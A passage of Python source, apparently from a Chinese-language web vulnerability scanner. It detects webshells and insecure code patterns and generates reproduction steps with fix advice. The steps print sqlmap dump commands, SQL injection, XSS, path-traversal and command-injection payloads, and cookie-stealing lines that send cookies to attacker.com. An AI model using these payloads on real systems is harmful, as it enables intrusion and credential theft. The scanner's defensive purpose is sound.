                    if is_chopper >= 1:
                        return {
                            "type": "中国菜刀Webshell",
                            "severity": "超高危",
                            "cvss": 10.0,
                            "detail": f"检测到菜刀类型一句话木马: {name}",
                            "url": f"{base_url}{path}",
                            "method": "POST",
                            "param": "菜刀连接密码(通常为单个字母)",
                            "proof": f"包含菜刀特征模式: {is_chopper} 处匹配",
                            "payload": "中国菜刀客户端连接",
                        }

                    # 蚁剑特征
                    ant_patterns = [
                        "antSword", "antsword", "ant_sword",
                        "base64_decode", "file_put_contents", "array_map",
                    ]
                    is_antsword = 0
                    for pat in ant_patterns:
                        if pat.lower() in text.lower():
                            is_antsword += 1

                    if is_antsword >= 2:
                        return {
                            "type": "蚁剑Webshell",
                            "severity": "超高危",
                            "cvss": 10.0,
                            "detail": f"检测到蚁剑类型Webshell: {name}",
                            "url": f"{base_url}{path}",
                            "method": "POST",
                            "param": "蚁剑连接密码",
                            "proof": f"包含蚁剑特征: {is_antsword} 处匹配",
                            "payload": "蚁剑(AntSword)客户端连接",
                        }

                    # 哥斯拉特征
                    godzilla_patterns = [
                        "godzilla", "Godzilla", "GODZILLA",
                        "class Dyn", "class Loader", "define('GL_",
                        "memcached", "java.lang.Runtime",
                        "ProcessBuilder", "getRuntime",
                    ]
                    is_godzilla = 0
                    for pat in godzilla_patterns:
                        if pat in text:
                            is_godzilla += 1

                    if is_godzilla >= 1:
                        return {
                            "type": "哥斯拉Webshell",
                            "severity": "超高危",
                            "cvss": 10.0,
                            "detail": f"检测到哥斯拉类型Webshell: {name}",
                            "url": f"{base_url}{path}",
                            "method": "POST",
                            "param": "哥斯拉连接密码",
                            "proof": f"包含哥斯拉特征: {is_godzilla} 处匹配",
                            "payload": "哥斯拉(Godzilla)客户端连接",
                        }

                    # 通用一句话木马检测
                    one_liner_patterns = [
                        r'eval\s*\(\s*(\$_[A-Z]+|base64|gzinflate)',
                        r'assert\s*\(\s*\$_',
                        r'assert\s*\(\s*base64',
                        r'call_user_func\s*\(\s*\$_',
                        r'preg_replace\s*\(\s*.*/e',
                        r'create_function\s*\(',
                        r'array_map\s*\(\s*[#"]?assert',
                    ]
                    import re as _re
                    for pat in one_liner_patterns:
                        if _re.search(pat, text, _re.IGNORECASE):
                            return {
                                "type": "一句话Webshell",
                                "severity": "超高危",
                                "cvss": 9.8,
                                "detail": f"检测到一句话木马: {name}",
                                "url": f"{base_url}{path}",
                                "method": "POST",
                                "param": "木马连接参数",
                                "proof": f"匹配危险函数模式: {pat}",
                                "payload": "菜刀/蚁剑/冰蝎客户端",
                            }

                    # 文件存在但不是典型Webshell - 仍标记为可疑
                    if path.endswith(('.php', '.jsp', '.asp', '.aspx')) and len(text) < 5000:
                        if any(kw in text.lower() for kw in ['eval', 'assert', 'system', 'exec', 'passthru', 'shell_exec']):
                            return {
                                "type": "可疑Webshell文件",
                                "severity": "高危",
                                "cvss": 7.5,
                                "detail": f"可疑文件包含危险函数: {name}",
                                "url": f"{base_url}{path}",
                                "method": "GET",
                                "proof": f"文件大小{len(text)}字节, 包含危险函数关键字",
                                "payload": "需人工确认",
                            }

                elif r.status_code == 403 or r.status_code == 401:
                    # 403/401也可能是受保护的Webshell
                    return {
                        "type": "可疑受限文件",
                        "severity": "中危",
                        "cvss": 5.0,
                        "detail": f"受限访问文件可能为Webshell: {name}",
                        "url": f"{base_url}{path}",
                        "method": "GET",
                        "proof": f"HTTP状态码: {r.status_code}",
                        "payload": "需进一步验证",
                    }

                return None
            except Exception:
                return None

        # 并发检测
        with ThreadPoolExecutor(max_workers=15) as executor:
            futures = [executor.submit(detect_webshell, p, n, s) for p, n, s in webshell_paths]
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    webshell_issues.append(result)
                    self._log(f"发现Webshell: {result['url']} - {result['type']}", "ERROR")

        for issue in webshell_issues:
            self._add_vulnerability(issue)

        self.results["webshell_detect"] = {
            "found": len(webshell_issues),
            "scanned_paths": len(webshell_paths),
        }
        self._log(f"Webshell检测完成，发现 {len(webshell_issues)} 个后门（扫描{len(webshell_paths)}个路径）")



    def _audit_php_code(self, code, file_url):
        """审计PHP代码 - 检测常见漏洞模式"""
        issues = []
        if not code:
            return issues

        import re as _re

        # 1. SQL注入检测
        sql_patterns = [
            (r'\$_(GET|POST|REQUEST|COOKIE|SERVER)\s*\[\s*["\']?\w+["\']?\s*\].*\.(mysql_|mysqli_|pg_|pdo)->?query',
             "SQL注入-直接拼接查询", "超高危", 9.8),
            (r'\$_(GET|POST|REQUEST)\s*\[[^\]]+\]\s*\.\s*"\s*(SELECT|INSERT|UPDATE|DELETE|DROP)',
             "SQL注入-字符串拼接", "超高危", 9.8),
            (r'(mysql_query|mysqli_query|pg_query)\s*\(\s*.*\$_(GET|POST|REQUEST)',
             "SQL注入-mysql函数", "超高危", 9.8),
            (r'\$sql\s*=\s*["\'][^"\']*\$_(GET|POST|REQUEST)',
             "SQL注入-变量拼接", "超高危", 9.8),
        ]
        for pattern, name, severity, cvss in sql_patterns:
            matches = _re.findall(pattern, code, _re.IGNORECASE)
            if matches:
                issues.append({
                    "type": "代码审计-PHP SQL注入",
                    "severity": severity,
                    "cvss": cvss,
                    "detail": f"{name} ({len(matches)}处)",
                    "url": file_url,
                    "method": "GET",
                    "proof": f"检测到 {len(matches)} 处潜在SQL注入点",
                    "payload": pattern[:80],
                })

        # 2. XSS检测
        xss_patterns = [
            (r'echo\s+\$_(GET|POST|REQUEST|SERVER|COOKIE)',
             "反射型XSS-直接输出用户输入", "高危", 7.5),
            (r'print\s+\$_(GET|POST|REQUEST)',
             "反射型XSS-print输出", "高危", 7.5),
            (r'\$_(GET|POST|REQUEST)\s*\[[^\]]+\].*echo',
             "反射型XSS-变量输出", "高危", 7.5),
        ]
        for pattern, name, severity, cvss in xss_patterns:
            if _re.search(pattern, code, _re.IGNORECASE):
                issues.append({
                    "type": "代码审计-PHP XSS",
                    "severity": severity,
                    "cvss": cvss,
                    "detail": name,
                    "url": file_url,
                    "method": "GET",
                    "proof": "代码中存在未过滤的用户输入输出",
                    "payload": pattern[:80],
                })

        # 3. 命令注入检测
        cmd_patterns = [
            (r'(system|exec|shell_exec|passthru|popen|proc_open|eval|assert)\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)',
             "命令/代码注入-危险函数", "超高危", 9.8),
            (r'`\s*\$_(GET|POST|REQUEST)',
             "命令注入-反引号", "超高危", 9.8),
        ]
        for pattern, name, severity, cvss in cmd_patterns:
            if _re.search(pattern, code, _re.IGNORECASE):
                issues.append({
                    "type": "代码审计-PHP 命令注入",
                    "severity": severity,
                    "cvss": cvss,
                    "detail": name,
                    "url": file_url,
                    "method": "GET",
                    "proof": "危险函数直接接收用户输入",
                    "payload": pattern[:80],
                })

        # 4. 文件包含/文件操作漏洞
        file_patterns = [
            (r'(include|require|include_once|require_once)\s*\(?\s*\$_(GET|POST|REQUEST)',
             "文件包含漏洞", "超高危", 9.8),
            (r'(fopen|file_get_contents|readfile|file)\s*\(\s*\$_(GET|POST|REQUEST)',
             "任意文件读取", "高危", 7.5),
            (r'file_put_contents\s*\(\s*\$_(GET|POST|REQUEST)',
             "任意文件写入", "超高危", 9.1),
            (r'unlink\s*\(\s*\$_(GET|POST|REQUEST)',
             "任意文件删除", "高危", 7.5),
        ]
        for pattern, name, severity, cvss in file_patterns:
            if _re.search(pattern, code, _re.IGNORECASE):
                issues.append({
                    "type": "代码审计-PHP 文件操作漏洞",
                    "severity": severity,
                    "cvss": cvss,
                    "detail": name,
                    "url": file_url,
                    "method": "GET",
                    "proof": "文件操作函数直接接收用户输入",
                    "payload": pattern[:80],
                })

        # 5. 反序列化漏洞
        if _re.search(r'unserialize\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)', code, _re.IGNORECASE):
            issues.append({
                "type": "代码审计-PHP 反序列化漏洞",
                "severity": "超高危",
                "cvss": 9.8,
                "detail": "unserialize直接接收用户输入",
                "url": file_url,
                "method": "POST",
                "proof": "unserialize()函数使用不可信数据",
                "payload": "unserialize($_GET/POST)",
            })

        # 6. 敏感信息泄露
        if _re.search(r'database.*password|db.*password|mysql.*password|DB_PASSWORD', code, _re.IGNORECASE):
            issues.append({
                "type": "代码审计-PHP 敏感信息泄露",
                "severity": "高危",
                "cvss": 7.5,
                "detail": "数据库密码硬编码",
                "url": file_url,
                "method": "GET",
                "proof": "源码中包含数据库连接信息",
                "payload": "password关键字",
            })

        if _re.search(r'api_key|secret_key|access_key|PRIVATE_KEY|AES_KEY', code, _re.IGNORECASE):
            issues.append({
                "type": "代码审计-PHP 密钥泄露",
                "severity": "高危",
                "cvss": 7.5,
                "detail": "API密钥/私钥硬编码",
                "url": file_url,
                "method": "GET",
                "proof": "源码中包含密钥硬编码",
                "payload": "api_key/secret_key",
            })

        return issues



    def _audit_js_code(self, code, file_url):
        """审计JavaScript代码 - 检测前端漏洞和敏感信息"""
        issues = []
        if not code:
            return issues

        import re as _re

        # 1. API密钥/Token泄露
        key_patterns = [
            (r'(?:api[_-]?key|apikey)\s*[:=]\s*["\']([A-Za-z0-9_\-]{16,})["\']',
             "API Key泄露", "高危", 7.5),
            (r'(?:secret[_-]?key|secret)\s*[:=]\s*["\']([A-Za-z0-9_\-]{16,})["\']',
             "Secret Key泄露", "高危", 7.5),
            (r'(?:access[_-]?token|auth[_-]?token|jwt)\s*[:=]\s*["\'](eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+)["\']',
             "JWT Token泄露", "高危", 7.5),
            (r'(?:password|passwd|pwd)\s*[:=]\s*["\']([^"\']{6,})["\']',
             "密码硬编码", "中危", 5.5),
            (r'AKIA[0-9A-Z]{16}',
             "AWS Access Key泄露", "超高危", 9.1),
            (r'AIza[0-9A-Za-z\-_]{35}',
             "Google API Key泄露", "高危", 7.5),
            (r'sk-[A-Za-z0-9]{20,}',
             "OpenAI Key泄露", "高危", 7.5),
            (r'ghp_[A-Za-z0-9]{36}',
             "GitHub Personal Token泄露", "超高危", 9.1),
            (r'-----BEGIN (RSA |EC |DSA )?PRIVATE KEY-----',
             "私钥泄露", "超高危", 9.8),
            (r'(?:smtp[_-]?password|mail[_-]?password)\s*[:=]\s*["\']([^"\']+)["\']',
             "SMTP密码泄露", "高危", 7.5),
        ]
        for pattern, name, severity, cvss in key_patterns:
            matches = _re.findall(pattern, code, _re.IGNORECASE)
            if matches:
                issues.append({
                    "type": "代码审计-JS 敏感信息泄露",
                    "severity": severity,
                    "cvss": cvss,
                    "detail": f"{name} ({len(matches)}处)",
                    "url": file_url,
                    "method": "GET",
                    "proof": f"在JS文件中检测到 {len(matches)} 处敏感信息",
                    "payload": str(matches[0])[:30] + "..." if matches else "",
                })

        # 2. DOM XSS检测
        dom_xss_patterns = [
            (r'document\.location\.hash[^;]*innerHTML|innerHTML\s*=\s*.*location\.hash',
             "DOM XSS-hash注入innerHTML"),
            (r'document\.write\s*\(\s*.*location\.(hash|search|href)',
             "DOM XSS-document.write"),
            (r'(innerHTML|outerHTML|document\.write)\s*=\s*.*\$_(GET|location)',
             "DOM XSS-直接写入DOM"),
            (r'eval\s*\(\s*.*location\.(hash|search)',
             "DOM XSS-eval执行URL参数"),
            (r'new\s+Function\s*\(\s*.*location\.(hash|search)',
             "DOM XSS-Function构造器"),
            (r'setTimeout\s*\(\s*["\'].+location\.(hash|search)',
             "DOM XSS-setTimeout注入"),
            (r'window\.location\s*=\s*.*location\.(hash|search)',
             "开放重定向-JS跳转"),
        ]
        for pattern, name in dom_xss_patterns:
            if _re.search(pattern, code, _re.IGNORECASE):
                sev = "高危" if "eval" in name.lower() or "function" in name.lower() else "中危"
                cvss = 7.5 if "高危" in sev else 5.5
                issues.append({
                    "type": "代码审计-JS DOM XSS",
                    "severity": sev,
                    "cvss": cvss,
                    "detail": name,
                    "url": file_url,
                    "method": "GET",
                    "proof": "用户可控数据流入危险DOM操作",
                    "payload": pattern[:60],
                })

        # 3. 原型污染
        if _re.search(r'Object\.assign|__proto__|\.merge\s*\(|deepmerge|lodash.*merge|\.extend\s*\(', code, _re.IGNORECASE):
            if _re.search(r'__proto__|constructor\.prototype', code):
                issues.append({
                    "type": "代码审计-JS 原型污染",
                    "severity": "高危",
                    "cvss": 7.5,
                    "detail": "存在原型污染风险",
                    "url": file_url,
                    "method": "GET",
                    "proof": "代码中存在__proto__或不安全的对象合并操作",
                    "payload": "__proto__ pollution",
                })

        # 4. 不安全的依赖/危险函数
        if _re.search(r'eval\s*\(|setTimeout\s*\(\s*["\']|setInterval\s*\(\s*["\']', code):
            issues.append({
                "type": "代码审计-JS 危险函数使用",
                "severity": "中危",
                "cvss": 5.5,
                "detail": "使用eval/setTimeout等危险函数",
                "url": file_url,
                "method": "GET",
                "proof": "代码中使用了可执行代码字符串的危险函数",
                "payload": "eval/setTimeout",
            })

        # 5. 硬编码后端API地址泄露
        api_matches = _re.findall(r'["\'](https?://[^"\']{8,})["\']', code)
        internal_apis = [m for m in api_matches if any(k in m.lower() for k in ['api.', 'internal', 'backend', 'dev.', 'test.', 'local', '192.168', '127.0.0.1', 'localhost'])]
        if internal_apis:
            issues.append({
                "type": "代码审计-JS 内部API泄露",
                "severity": "低危",
                "cvss": 3.5,
                "detail": f"前端JS泄露 {len(internal_apis)} 个内部API地址",
                "url": file_url,
                "method": "GET",
                "proof": "硬编码的内部/后端API地址",
                "payload": str(internal_apis[:3]),
            })

        # 6. WebSocket连接信息泄露
        ws_matches = _re.findall(r'["\'](wss?://[^"\']+)["\']', code)
        if ws_matches:
            issues.append({
                "type": "代码审计-JS WebSocket信息泄露",
                "severity": "信息",
                "cvss": 0.0,
                "detail": f"发现 {len(ws_matches)} 个WebSocket端点",
                "url": file_url,
                "method": "GET",
                "proof": "JS中硬编码的WebSocket连接信息",
                "payload": str(ws_matches[:3]),
            })

        return issues



    def _audit_python_code(self, code, file_url):
        """审计Python代码 - 检测常见漏洞模式"""
        issues = []
        if not code:
            return issues

        import re as _re

        # 1. SQL注入
        if _re.search(r'execute\s*\(\s*f?["\'][^"\']*\{', code) or _re.search(r'execute\s*\(\s*["\'][^"\']*%\s*\(', code):
            issues.append({
                "type": "代码审计-Python SQL注入",
                "severity": "超高危",
                "cvss": 9.8,
                "detail": "SQL查询使用字符串格式化拼接",
                "url": file_url,
                "method": "GET",
                "proof": "检测到f-string或%格式化的SQL查询",
                "payload": "execute(f'...{var}...')",
            })

        # 2. 命令注入
        cmd_pat = [
            (r'os\.system\s*\(\s*request\.', "命令注入-os.system"),
            (r'subprocess\.(call|run|Popen)\s*\(\s*.*request\.', "命令注入-subprocess"),
            (r'eval\s*\(\s*request\.', "代码注入-eval"),
            (r'exec\s*\(\s*request\.', "代码注入-exec"),
        ]
        for pattern, name in cmd_pat:
            if _re.search(pattern, code, _re.IGNORECASE):
                issues.append({
                    "type": "代码审计-Python 命令/代码注入",
                    "severity": "超高危",
                    "cvss": 9.8,
                    "detail": name,
                    "url": file_url,
                    "method": "POST",
                    "proof": "危险函数直接接收用户输入",
                    "payload": pattern[:60],
                })

        # 3. SSTI模板注入
        if _re.search(r'render_template_string\s*\(\s*request\.|Template\s*\(\s*request\.', code):
            issues.append({
                "type": "代码审计-Python SSTI模板注入",
                "severity": "超高危",
                "cvss": 9.8,
                "detail": "用户输入直接传递给模板渲染",
                "url": file_url,
                "method": "GET",
                "proof": "render_template_string使用用户可控数据",
                "payload": "render_template_string(request...)",
            })

        # 4. Pickle反序列化
        if _re.search(r'pickle\.loads?\s*\(\s*request\.|pickle\.Unpickler', code):
            issues.append({
                "type": "代码审计-Python 反序列化漏洞",
                "severity": "超高危",
                "cvss": 9.8,
                "detail": "pickle反序列化用户输入",
                "url": file_url,
                "method": "POST",
                "proof": "pickle.loads()使用不可信数据",
                "payload": "pickle.loads(request...)",
            })

        # 5. 路径遍历
        if _re.search(r'open\s*\(\s*request\.|send_file\s*\(\s*request\.', code):
            issues.append({
                "type": "代码审计-Python 路径遍历",
                "severity": "高危",
                "cvss": 7.5,
                "detail": "文件操作函数接收用户可控路径",
                "url": file_url,
                "method": "GET",
                "proof": "open/send_file使用用户输入作为路径",
                "payload": "open(request...)",
            })

        return issues



    def deep_scan(self):

        if not self.deep_mode:

            self._log("深度扫描未启用", "INFO")

            return

        self._log("开始深度漏洞扫描（调用Nuclei）...")

        nuclei_path = shutil.which("nuclei")

        if not nuclei_path:

            self._log("未找到Nuclei，深度扫描跳过。请安装: https://github.com/projectdiscovery/nuclei", "WARN")

            return

        

        target_url = f"https://{self.domain}"

        http_info = self.results.get("http_info", {})

        if http_info:

            first_scheme = next(iter(http_info))

            target_url = f"{first_scheme}://{self.domain}"

        else:

            target_url = f"http://{self.domain}"

        

        self._log("调用Nuclei进行扫描（可能耗时较长）...")

        try:

            cmd = [nuclei_path, "-u", target_url, "-severity", "critical,high,medium", "-json", "-o", "nuclei_output.json"]

            self._log(f"执行命令: {' '.join(cmd)}")

            result = subprocess.run(cmd, capture_output=True, text=True, timeout=600)

            if result.returncode == 0 or result.returncode == 1:

                self._log("Nuclei扫描完成，解析结果...")

                vulnerabilities = []

                for line in result.stdout.strip().split('\n'):

                    if line:

                        try:

                            data = json.loads(line)

                            severity = data.get("info", {}).get("severity", "unknown")

                            cvss_map = {"critical": 9.5, "high": 7.5, "medium": 5.5, "low": 2.0}

                            severity_cn_map = {"critical": "超高危", "high": "高危", "medium": "中危", "low": "低危", "unknown": "信息"}

                            vuln = {

                                "type": data.get("info", {}).get("name", "Unknown"),

                                "severity": severity_cn_map.get(severity, "信息"),

                                "cvss": cvss_map.get(severity, 5.0),

                                "detail": data.get("matched-at", ""),

                                "url": data.get("matched-at", ""),

                                "proof": data.get("extracted-results", []) or data.get("response", "")

                            }

                            if severity in ["critical", "high", "medium", "low"]:

                                vulnerabilities.append(vuln)

                        except:

                            pass

                self.results["deep_scan_results"]["nuclei"] = vulnerabilities

                self.results["vulnerabilities"].extend(vulnerabilities)

                self._log(f"Nuclei发现 {len(vulnerabilities)} 个漏洞")

            else:

                self._log(f"Nuclei执行失败，返回码: {result.returncode}", "ERROR")

        except subprocess.TimeoutExpired:

            self._log("Nuclei扫描超时", "ERROR")

        except Exception as e:

            self._log(f"Nuclei调用异常: {e}", "ERROR")



    def generate_exploit_steps(self):

        """生成漏洞复现步骤和CVSS评分（详细版）"""

        self._log("生成漏洞复现步骤与CVSS评分...")

        steps = []

        vulns = self.results.get("vulnerabilities", [])

        vulns.sort(key=lambda x: x.get("cvss", 0), reverse=True)

        severity_counts = {"超高危": 0, "高危": 0, "中危": 0, "低危": 0, "信息": 0}

        for v in vulns:

            sev = v.get("severity", "信息")

            severity_counts[sev] = severity_counts.get(sev, 0) + 1

        self.results["severity_summary"] = severity_counts



        for vuln in vulns:

            vtype = vuln.get("type", "")

            cvss = vuln.get("cvss", 0)

            severity = vuln.get("severity", "信息")

            url = vuln.get("url", "")

            detail = vuln.get("detail", "")

            proof = vuln.get("proof", "")



            step = f"\n【{severity} | CVSS: {cvss}/10.0】{vtype}\n位置: {url}\n详情: {detail}\n"

            if proof:

                step += f"证明: {proof}\n"



            # ───── SQL Injection ─────

            if "SQL Injection" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - sqlmap (推荐)

  - Burp Suite / OWASP ZAP

  - curl / wget



复现步骤:

  1. 【初步检测】使用sqlmap自动检测

     $ sqlmap -u "{url}" --batch --level=3 --risk=3



  2. 【数据库枚举】列出所有数据库

     $ sqlmap -u "{url}" --dbs --batch



  3. 【表枚举】列出指定数据库的表

     $ sqlmap -u "{url}" -D <数据库名> --tables --batch



  4. 【数据导出】导出表内容

     $ sqlmap -u "{url}" -D <数据库名> -T <表名> --dump --batch



  5. 【手工验证】在参数后添加单引号

     → 原始URL: {url}

     → 测试URL: {url}&test='



  6. 【联合查询】尝试获取数据库信息

     → UNION SELECT 1,version(),user(),database()--

     → UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables--



  7. 【报错注入】(MySQL)

     → AND extractvalue(1,concat(0x7e,(select version())))

     → AND updatexml(1,concat(0x7e,(select user())),1)



  8. 【布尔盲注】

     → AND (select count(*) from users)>0

     → AND ascii(substr((select version()),1,1))>50



修复建议:

  ✓ 使用参数化查询（Prepared Statement）

  ✓ 使用ORM框架（如SQLAlchemy、Django ORM）

  ✓ 对用户输入进行严格过滤和转义

  ✓ 使用白名单验证参数值

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── XSS ─────

            elif "XSS" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - Burp Suite (推荐)

  - OWASP ZAP

  - XSS Hunter / BeEF

  - Firefox + XSS Me 插件



复现步骤:

  1. 【反射型XSS测试】

     → 测试payload: <script>alert(1)</script>

     → 编码payload: %3Cscript%3Ealert%281%29%3C%2Fscript%3E



  2. 【存储型XSS测试】

     → 在表单提交以下内容:

        <img src=x onerror=alert(document.domain)>

        <svg/onload=alert(1)>

        <body onload=alert(1)>



  3. 【DOM型XSS测试】

     → 使用开发者工具查看页面JavaScript

     → 搜索: document.write(), innerHTML, eval()



  4. 【绕过技巧】

     → 大小写混淆: <ScRiPt>alert(1)</ScRiPt>

     → 事件属性: <div onmouseover=alert(1)>Hover me</div>

     → SVG向量: <svg><script>alert(1)</script></svg>

     → 编码绕过: &#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;



  5. 【Cookie窃取】

     → <img src=x onerror=fetch('http://attacker.com/cookie?c='+document.cookie)>

     → <script>new Image().src='http://attacker.com?c='+document.cookie</script>



  6. 【持久化会话劫持】

     → 创建持久XSS payload获取受害者会话

     → 使用Burp Suite的Repeater模块测试



修复建议:

  ✓ 对所有输出进行HTML实体编码

  ✓ 使用textContent替代innerHTML

  ✓ 配置CSP（内容安全策略）

  ✓ 设置HttpOnly标志保护Cookie

  ✓ 使用XSS过滤器（如DOMPurify）

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── Directory Listing ─────

            elif "Directory Listing" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - 浏览器

  - curl / wget

  - dirbuster / gobuster

  - ffuf



复现步骤:

  1. 【直接访问】在浏览器中访问

     → {url}



  2. 【curl验证】

     $ curl -s -I "{url}" | head -10



  3. 【递归下载】

     $ wget -r -np -l 3 "{url}"



  4. 【目录爆破】使用gobuster

     $ gobuster dir -u "{url}" -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-small.txt



  5. 【目录爆破】使用ffuf

     $ ffuf -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-small.txt -u "{url}/FUZZ"



  6. 【常见路径探测】

     → {url}/.git/

     → {url}/.svn/

     → {url}/backup/

     → {url}/uploads/

     → {url}/admin/

     → {url}/config/

     → {url}/logs/



修复建议:

  ✓ 在Apache中设置: Options -Indexes

  ✓ 在Nginx中设置: autoindex off;

  ✓ 为敏感目录添加index.html

  ✓ 使用.htaccess限制目录访问

  ✓ 配置404页面代替目录列表

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── Sensitive File ─────

            elif "Sensitive File" in vtype:

                base_dir = url.rsplit('/', 1)[0] if '/' in url else url

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - 浏览器

  - curl / wget

  - nikto

  - nmap --script=http-enum



复现步骤:

  1. 【直接访问】在浏览器中访问文件

     → {url}



  2. 【curl下载】

     $ curl -s "{url}" > sensitive_file.txt



  3. 【wget下载】

     $ wget "{url}"



  4. 【文件内容分析】

     $ head -50 sensitive_file.txt

     $ grep -i "password|secret|api|key" sensitive_file.txt



  5. 【常见敏感文件探测】

     → {base_dir}/.env

     → {base_dir}/.git/config

     → {base_dir}/config.php

     → {base_dir}/database.php

     → {base_dir}/wp-config.php

     → {base_dir}/.htaccess

     → {base_dir}/backup.sql

     → {base_dir}/dump.sql

     → {base_dir}/web.config

     → {base_dir}/appsettings.json



  6. 【文件扩展名枚举】

     $ ffuf -w extensions.txt -u "{url}.FUZZ"



修复建议:

  ✓ 删除或移动敏感配置文件

  ✓ 使用环境变量存储敏感信息

  ✓ 限制配置文件的访问权限（chmod 600）

  ✓ 使用.gitignore排除敏感文件

  ✓ 配置Web服务器禁止访问配置文件

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── Sensitive Information ─────

            elif "Sensitive Information" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - 浏览器开发者工具

  - curl + grep

  - Burp Suite

  - grep / ripgrep



复现步骤:

  1. 【查看页面源代码】

     → 右键 → 查看页面源代码

     → Ctrl+U (Chrome/Firefox)



  2. 【搜索敏感关键词】

     $ curl -s "{url}" | grep -iE "email|password|secret|api|key|token"



  3. 【正则匹配邮箱】

     $ curl -s "{url}" | grep -E "[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{{2,}}"



  4. 【正则匹配手机号】

     $ curl -s "{url}" | grep -E "1[3-9][0-9]{{9}}"



  5. 【正则匹配API密钥】

     $ curl -s "{url}" | grep -E "[A-Za-z0-9]{{32}}|[A-Za-z0-9]{{40}}"



  6. 【JavaScript分析】

     → 查看页面中的JS文件

     → 搜索API密钥、token、硬编码密码



  7. 【响应头分析】

     $ curl -I "{url}"



  8. 【备份文件扫描】

     $ ffuf -w backup_extensions.txt -u "{url}.FUZZ"



  9. 【历史Git记录】

     → 访问: {url}/.git/logs/HEAD

     → 使用git-dumper工具: git-dumper {url}/.git/ ./repo_dump



修复建议:

  ✓ 移除页面中暴露的敏感信息

  ✓ 使用环境变量存储API密钥

  ✓ 对日志中的敏感数据进行脱敏处理

  ✓ 使用HTTPS保护传输中的数据

  ✓ 定期进行代码审计

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── Security Header ─────

            elif "Security Header" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - curl

  - Burp Suite

  - OWASP ZAP

  - securityheaders.com



复现步骤:

  1. 【查看响应头】

     $ curl -I "{url}"



  2. 【检查缺失的安全头】

     → Content-Security-Policy (CSP)

     → X-Content-Type-Options

     → X-Frame-Options

     → X-XSS-Protection

     → Strict-Transport-Security (HSTS)

     → Referrer-Policy

     → Permissions-Policy

     → Expect-CT



  3. 【在线检测】

     → 访问: https://securityheaders.com/?q={url}



  4. 【curl详细分析】

     $ curl -s -I "{url}" | grep -E "(Content-Security-Policy|X-Content-Type-Options|X-Frame-Options|Strict-Transport-Security)" || echo "安全头缺失"



  5. 【HSTS检测】

     $ curl -s -I "{url}" | grep -i "strict-transport-security"



  6. 【CSP检测】

     $ curl -s -I "{url}" | grep -i "content-security-policy"



修复建议:

  ✓ 添加 Content-Security-Policy: default-src 'self'

  ✓ 添加 X-Content-Type-Options: nosniff

  ✓ 添加 X-Frame-Options: DENY

  ✓ 添加 X-XSS-Protection: 1; mode=block

  ✓ 添加 Strict-Transport-Security: max-age=31536000

  ✓ 添加 Referrer-Policy: strict-origin-when-cross-origin

  ✓ 添加 Permissions-Policy: geolocation=(self), camera=()

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── Path Traversal ─────

            elif "Path Traversal" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - curl

  - Burp Suite

  - ffuf / wfuzz



复现步骤:

  1. 【基本遍历】

     → {url}../etc/passwd

     → {url}../../etc/passwd

     → {url}../../../etc/passwd



  2. 【URL编码绕过】

     → %2e%2e/%2e%2e/etc/passwd

     → %252e%252e/%252e%252e/etc/passwd



  3. 【双重编码绕过】

     → %252e%252e%252fetc%252fpasswd



  4. 【空字节绕过】

     → ../../etc/passwd%00.txt



  5. 【常见目标文件】

     → /etc/passwd, /etc/shadow, /etc/hosts

     → /etc/httpd/conf/httpd.conf

     → /etc/nginx/nginx.conf

     → /var/log/apache2/access.log

     → /proc/self/environ



  6. 【Windows路径】

     → ..\\..\\Windows\\System32\\config\\SAM

     → ..\\..\\Windows\\win.ini



  7. 【curl测试】

     $ curl "{url}../etc/passwd"



修复建议:

  ✓ 对用户输入进行规范化处理（realpath）

  ✓ 使用白名单验证文件路径

  ✓ 禁止使用..和绝对路径

  ✓ 使用chroot限制文件访问范围

  ✓ 配置open_basedir（PHP）

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── Command Injection ─────

            elif "Command Injection" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - curl

  - Burp Suite

  - netcat



复现步骤:

  1. 【基本命令注入】

     → {url};id

     → {url};whoami

     → {url}|id



  2. 【Windows命令注入】

     → {url};dir

     → {url};ipconfig

     → {url}|systeminfo



  3. 【命令分隔符】

     → ;  分号（Unix/Windows）

     → |  管道符（Unix/Windows）

     → && 逻辑与（Unix/Windows）

     → || 逻辑或（Unix/Windows）



  4. 【反向Shell】

